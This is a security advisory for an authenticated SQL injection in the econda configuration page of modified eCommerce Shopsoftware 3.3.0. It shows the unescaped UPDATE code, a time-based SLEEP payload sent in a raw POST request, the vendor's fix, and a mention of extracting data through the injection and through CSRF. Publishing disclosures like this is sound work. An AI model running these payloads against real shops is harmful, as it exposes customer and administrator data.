# SQL Injection in modified eCommerce Shopsoftware — `admin/econda.php`

| Field | Value |
|---|---|
| Product | modified eCommerce Shopsoftware (modified-shop) |
| Vendor | https://www.modified-shop.org |
| Affected version | 3.3.0 rev 16825 and earlier |
| Fixed in | 3.3.1 |
| Component | Administration back-end, econda tracking configuration |
| File | `admin/econda.php` |
| Parameter | `TRACKING_ECONDA_ID` / `TRACKING_ECONDA_ACTIVE` (POST, `action=save`) |
| Vulnerability | SQL Injection (authenticated) |
| CWE | CWE-89: Improper Neutralization of Special Elements used in an SQL Command |
| CVSS 3.1 | 4.9 (Medium) — `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:L/A:N` |
| CVE ID | Pending |
| Researcher | macoy |

## Summary

The econda tracking configuration screen of the modified eCommerce Shopsoftware
administration back-end is affected by an authenticated SQL injection. When the
configuration is saved (`action=save`), each configuration value posted by the user is
concatenated directly into an `UPDATE` statement without escaping, allowing an
authenticated administrator to inject arbitrary SQL.

## Technical details

In `admin/econda.php`, the `save` action iterates over the configuration keys of
configuration group 23 (`TRACKING_ECONDA_ACTIVE`, `TRACKING_ECONDA_ID`) and writes the
matching POST value back to the database:

```php
case 'save':
    $configuration_query = xtc_db_query("select configuration_key,... from "
        . TABLE_CONFIGURATION . " where configuration_group_id = '23' order by sort_order");
    while ($configuration = xtc_db_fetch_array($configuration_query))
        xtc_db_query("UPDATE ".TABLE_CONFIGURATION." SET configuration_value='"
            . $_POST[$configuration['configuration_key']]
            . "' where configuration_key='".$configuration['configuration_key']."'");
```

The POST value is used verbatim. The global admin input filter
(`includes/classes/inputfilter.php`, applied in `admin/includes/application_top.php`) is a
per-parameter-name allow-list: it forces `oID`, `pID`, `bID`, etc. to be numeric and strips
tags from `search`, but any parameter whose name is not listed — including
`TRACKING_ECONDA_ID` — is passed through unchanged. The value therefore reaches the
`UPDATE` statement unescaped and breaks out of the quoted `configuration_value` literal.

## Proof of concept

Authenticated as an administrator, submit the econda configuration form (or the equivalent
request) with a time-based payload in `TRACKING_ECONDA_ID`:

```http
POST /admin/econda.php?action=save HTTP/1.1
Host: <target>
Cookie: <valid admin session>
Content-Type: application/x-www-form-urlencoded

TRACKING_ECONDA_ACTIVE=true&TRACKING_ECONDA_ID='||(SELECT SLEEP(5))||'
```

The application builds and executes:

```sql
UPDATE configuration SET configuration_value='' || (SELECT SLEEP(5)) || ''
  where configuration_key='TRACKING_ECONDA_ID'
```

The response is delayed by the injected `SLEEP`, confirming that the `configuration_value`
field is injectable. The same entry point can be used for boolean/error-based extraction of
arbitrary data from the database (for example customer and administrator records).

## Impact

An authenticated administrator can execute arbitrary SQL in the shop database, including
reading data the application would not otherwise expose (such as stored password hashes of
all back-end users and customers). The action is not protected by a CSRF token, so the
injection can additionally be triggered through a forged request against a logged-in
administrator.

## Remediation

Escape the value before it is placed in the statement, as the vendor did in 3.3.1:

```php
xtc_db_query("UPDATE ".TABLE_CONFIGURATION." SET configuration_value='"
    . xtc_db_input($_POST[$configuration['configuration_key']])
    . "' where configuration_key='".$configuration['configuration_key']."'");
```

Prefer parameterized queries where available. Fixed in modified eCommerce Shopsoftware 3.3.1.

## References

- https://www.modified-shop.org
- https://github.com/modified-shop/modified-shop
- https://cwe.mitre.org/data/definitions/89.html

## Credit

Discovered by **macoy**.
